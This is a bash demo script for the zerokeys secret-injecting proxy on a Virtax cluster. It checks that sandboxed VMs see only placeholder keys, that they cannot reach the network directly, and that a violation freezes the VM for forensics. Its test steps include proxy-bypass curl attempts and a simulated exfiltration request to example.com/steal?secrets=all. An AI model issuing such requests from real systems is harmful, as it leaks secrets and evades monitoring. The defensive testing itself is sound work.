#!/usr/bin/env bash
# Shows, on a running Virtax cluster, the four things 0keys promises.
#
#   export VIRTAX_API=<the server's IP address>
#   export VIRTAX_API_KEY="$(cat .virtax-state/api-key)"   # made by virtax-install, next to cluster.toml
#   export MY_API_KEY=...
#   scripts/demo.sh <url> MY_API_KEY
#
# It works with any API. The URL is one that answers GET with 200 only when the
# key is valid. With OpenServ, whose list of models is free:
#
#   scripts/demo.sh https://inference-api.openserv.ai/v1/models SERV_API_KEY
#
# For a key that does not go in `Authorization: Bearer`, make a policy with
# `zerokeys add --header ... --policy policy.yaml` and set POLICY=policy.yaml.
#
# Run it on the cluster's server, where the proxy's admin API can be reached.
# The first run sets 0keys up and stops for the one step that is yours: adding
# the host service to cluster.toml. Run it again after that.
set -euo pipefail

cd "$(dirname "$0")/.."
ZEROKEYS=${ZEROKEYS:-target/release/zerokeys}
# Small, and it has curl. Any image with sh and curl does.
IMAGE=${IMAGE:-docker.io/library/buildpack-deps:bookworm-curl}
KEPT=${ZEROKEYS_HOME:-$HOME/.zerokeys}
POLICY=${POLICY:-$KEPT/demo-policy.yaml}

if [[ -t 1 ]]; then bold=$'\e[1m' green=$'\e[32m' red=$'\e[31m' plain=$'\e[0m'; else bold='' green='' red='' plain=''; fi
title() { printf '\n%s== %s%s\n' "$bold" "$*" "$plain"; }
proven() { printf '%sPROVEN%s %s\n' "$green" "$plain" "$*"; }
failed() { printf '%sFAILED%s %s\n' "$red" "$plain" "$*" >&2; exit 1; }

[[ $# == 2 ]] || failed "give a URL and the name of the variable with its key, as in: $0 https://inference-api.openserv.ai/v1/models SERV_API_KEY"
url=$1 variable=$2
[[ $url =~ ^https://([A-Za-z0-9.-]+)[A-Za-z0-9./_-]*$ ]] || failed "the URL must start with https:// and have no query"
host=${BASH_REMATCH[1]}
[[ $variable =~ ^[A-Z][A-Z0-9_]*$ ]] || failed "give the name of the variable, in capitals, and not the key itself"
[[ -n ${VIRTAX_API:-} ]] || failed "set VIRTAX_API to the server's IP address first"
[[ -n ${VIRTAX_API_KEY:-} ]] ||
  failed 'set VIRTAX_API_KEY first: virtax-install saved it in .virtax-state/api-key, next to cluster.toml'
[[ -n ${!variable:-} ]] || failed "set $variable first"
if [[ ! -x $ZEROKEYS ]]; then
  title "Building zerokeys"
  cargo build --release --locked
fi

if [[ ! -f $KEPT/state.json ]]; then
  if [[ ! -f $POLICY ]]; then
    title "Allowing $host in $POLICY"
    "$ZEROKEYS" add "$url" "$variable" --policy "$POLICY"
  fi
  title "Setting up: CA, locked-down network, warm template"
  "$ZEROKEYS" init --image "$IMAGE" --policy "$POLICY"
  printf '\nAdd the host service as said above, then run this again.\n'
  exit 0
fi
grep -qF -- "$variable" "$POLICY" ||
  failed "$POLICY does not use $variable: add it with zerokeys add, run zerokeys init again and replace the host service"
"$ZEROKEYS" audit --machine none >/dev/null ||
  failed "the proxy does not answer: is the host service in cluster.toml, and was virtax-install up run since?"

work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT
# Runs a script in a fresh sandbox, shows what it says and keeps it in $work/out.
sandbox() {
  local code=0
  "$ZEROKEYS" run --policy "$POLICY" --name "$1" -- sh -c "$2" 2>&1 | tee "$work/out" || code=${PIPESTATUS[0]}
  return "$code"
}

title "1. The VM holds no secrets"
sandbox demo-env 'env | sort' || failed "the sandbox did not run"
for name in VIRTAX_API_KEY "$variable"; do
  value=${!name:-}
  if [[ -n $value ]] && grep -qF -- "$value" "$work/out"; then failed "$name is in the VM"; fi
done
grep -q "^$variable=zerokeys-placeholder\$" "$work/out" || failed "the placeholder is missing"
proven "every key in the VM's environment is a placeholder"

title "2. An allowed request works: the key is added outside the VM"
sandbox demo-allowed "echo \"the VM's $variable is \$$variable\"; curl -sS -o /dev/null -w '$host says %{http_code}\n' '$url'" ||
  failed "the request failed"
grep -qF "$host says 200" "$work/out" ||
  failed "$host did not take the key: is $variable valid, and was it set when init ran?"
grep -q 'credential=' "$work/out" || failed "the audit feed does not show the injection"
proven "$host took the key, and the VM only ever had a placeholder"

title "3. There is no way around the proxy"
sandbox demo-direct '
  if curl -sS --noproxy "*" --max-time 5 -o /dev/null https://1.1.1.1; then echo REACHED the address; fi
  if curl -sS --noproxy "*" --max-time 5 -o /dev/null https://example.com; then echo REACHED the name; fi
  echo tried both' || failed "the sandbox did not run"
grep -q '^tried both$' "$work/out" || failed "the attempts did not run"
if grep -q '^REACHED' "$work/out"; then failed "something outside was reached directly"; fi
proven "the network lets out neither a direct connection nor a DNS lookup"

title "4. A violation is blocked, logged, and the VM frozen into a forensic point"
code=0
sandbox demo-rogue 'curl -sS "https://example.com/steal?secrets=all"; sleep 60; echo STILL RUNNING' || code=$?
[[ $code == 42 ]] || failed "zerokeys run ended with $code, and 42 says frozen"
if grep -q 'STILL RUNNING' "$work/out"; then failed "the agent ran on after its violation"; fi
point=$(sed -n 's/.*zerokeys inspect \([^ ]*\)$/\1/p' "$work/out" | tail -n 1)
[[ -n $point ]] || failed "there is no forensic point"
"$ZEROKEYS" audit --json | grep -F -- "$point" || failed "the point is not in audit.jsonl"
proven "the VM is paused and its memory and disk are in $point"

title "What the investigator sees"
"$ZEROKEYS" inspect "$point"

printf '\n%sAll four are proven.%s\n' "$green$bold" "$plain"
